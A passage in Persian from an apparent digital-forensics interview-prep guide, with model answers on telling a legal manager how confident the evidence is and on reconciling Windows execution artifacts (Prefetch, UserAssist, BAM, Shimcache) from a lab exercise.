سؤال بعدی : «در INC-2027-002 چرا هر دو را گرفتی؟» جواب کوتاه : image از snapshot ارزان بود و پرونده ممکن است به تصمیم انضباطی برسد. triage از روی image برای جواب همان روز.

### 12. ‏[L3] انتقال عدم قطعیت به مدیر حقوقی

جواب نمونه :
- جواب را به ادعاهای جدا می‌شکنم، هر کدام با یک کلمه‌ی اطمینان : بالا، متوسط، ثابت نشده.
- حساب و آدم را جدا می‌گویم.
- می‌گویم کدام شاهد دیگر سطح اطمینان را بالا می‌برد : مصاحبه، کارت، دوربین، حافظه.
- محدودیت‌ها را مکتوب می‌کنم : log پاک‌شده، زمان کوری SIEM.
- توصیه می‌کنم تصمیم فقط روی شواهد دیسک گرفته نشود، اگر C9 ثابت نشده.
- همه را کتبی، با شماره‌ی evidence، و آماده برای بازبینی یک متخصص دیگر.

چه چیزی را می‌سنجد : ارتباط با غیرفنی، و مسئولیت حرفه‌ای در برابر آدمی که از گزارش آسیب می‌بیند.
جواب ضعیف : «می‌گویم 90 درصد مطمئنم.» عدد بی‌پشتوانه است و در دعوای حقوقی اولین چیزی است که از تو می‌پرسند از کجا آوردی.
سؤال بعدی : «اگر مدیر بگوید فقط بله یا نه می‌خواهم؟» جواب کوتاه : برای «حساب X اجرا کرد» بله. برای «آدم Y اجرا کرد» جواب من «شواهد دیسک این را ثابت نمی‌کند» است. این را مکتوب می‌دهم.

### 13. ‏[L2] ‏artifact ای که در lab گمراهت کرد

جواب نمونه، از تمرین همین فصل :
- در تمرین BonusCalc اول فقط UserAssist ‏`m.ahmadi` را دیدم و فکر کردم او هر دو اجرا را انجام داده.
- ‏Prefetch دو اجرا داشت و UserAssist یکی. همین اختلاف را دنبال کردم.
- ‏BAM دو SID داشت. اجرای دوم زیر it.admin بود، با runas از session ‏`m.ahmadi`.
- درس : تعدادها را بین artifact‌ها تطبیق می‌دهم و BAM را برای همه‌ی SID‌ها می‌خوانم، نه فقط مالک پروفایل.
- یک مثال دوم اگر وقت بود : Shimcache خالی از ماشین روشن، و فهمیدن آن با Kernel-General 12 و 13.

چه چیزی را می‌سنجد : تجربه‌ی واقعی و صداقت. مصاحبه‌گر می‌خواهد ببیند اشتباه کرده‌ای و از آن یاد گرفته‌ای.
جواب ضعیف : «artifact‌ها هیچ‌وقت گمراهم نکرده‌اند.» یا داستانی که جزئیات فنی ندارد. هر دو نشان می‌دهند کار عملی نکرده‌ای.
سؤال بعدی : «حالا در هر پرونده‌ی اجرا اول چه چیزی را چک می‌کنی؟» جواب کوتاه : زمان آخرین shutdown و boot، و این‌که collection از ماشین روشن است یا خاموش. این تعیین می‌کند به کدام artifact اعتماد کنم.
